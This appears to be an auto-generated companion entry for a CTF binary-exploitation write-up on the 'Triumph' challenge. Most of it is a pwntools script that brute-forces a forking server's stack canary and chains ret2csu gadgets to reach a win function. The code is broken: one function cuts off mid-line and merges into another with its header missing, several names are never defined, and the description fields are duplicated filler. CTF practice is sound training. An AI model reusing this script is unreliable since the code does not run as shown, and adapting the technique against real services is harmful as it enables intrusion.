# Triumph

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B7EC896A6DAFB696`
> Repository: aymanbenayad/MCSC2026-CTF
> Original path: pwn/triumph/solve/README.md
> Source: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/triumph/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** MCSC 2026 CTF
**Difficulty:** 

## Description

Description: "nc HOST PORT" The file triumph was provided.

## Concept

Description: "nc HOST PORT" The file triumph was provided.

## Objective

Reproduce the documented solution for Triumph and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup

## Tools

netcat, pwntools, gdb, checksec, file

## Phases

### analysis: Writeup

This challenge combines byte per byte bruteforce for the canary, since it will be the same everytime (main forking the challenge), then a ret2csu to the win function:

```py
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB: 
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE: 
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else: 
        return process([exe] + argv, *a, **kw)
    
def send_payload(payload):
    io.sendline(payload)
    return io.recvline()

def unpack_ptr(ptr):
    if (len(ptr)  ", b"1")
            payload = b"A" * 72
            payload += canary + bytes([b])
            io.sendafter(b": ", payload)

            data = io.recvline()
            if b"Stack" not in data:
                canary += bytes([b])
                print(f"[+] Found byte {i+1}/8 : {hex(b)}")
                break

    return u64(canary)
padding = 72
gadget1 = 0x4016ea
gadget2 = 0x4016d0
init_pointer = 0x4000f8
arg1 = 0x411ce80b
arg2 = 0x390b860bde023111
arg3 = 0x3e6e714da268c0cc #no gadget for rdx -> csu
canary = get_canary()
print(b"Canary found: ",  hex(canary))
context.log_level = 'debug'
payload = flat(
    b"A" * padding,
    canary,
    0x0,
    gadget1,
    0x0, #rbx=0
    0x1, #rbp=1 cuz of cmp rbx, rbp
    arg1, #r12 -> edi
    arg2, #r13 -> rsi
    arg3, #r14 -> rdx
    init_pointer, #r15 so that call *r15 calls init
    gadget2, 
    7*p64(0x0), #6 pops and the rsp one
    elf.functions.win
)
io.sendlineafter(b"> ", b"1")
io.sendafter(b": ", payload)
io.sendlineafter(b"> ", b"2")
io.interactive()
```

## Source

- Repository: `aymanbenayad/MCSC2026-CTF`
- Path: `pwn/triumph/solve/README.md`
- Commit: `5aa8c46c6475c32779b0983423874246b7aa6ff8`
- URL: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/triumph/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
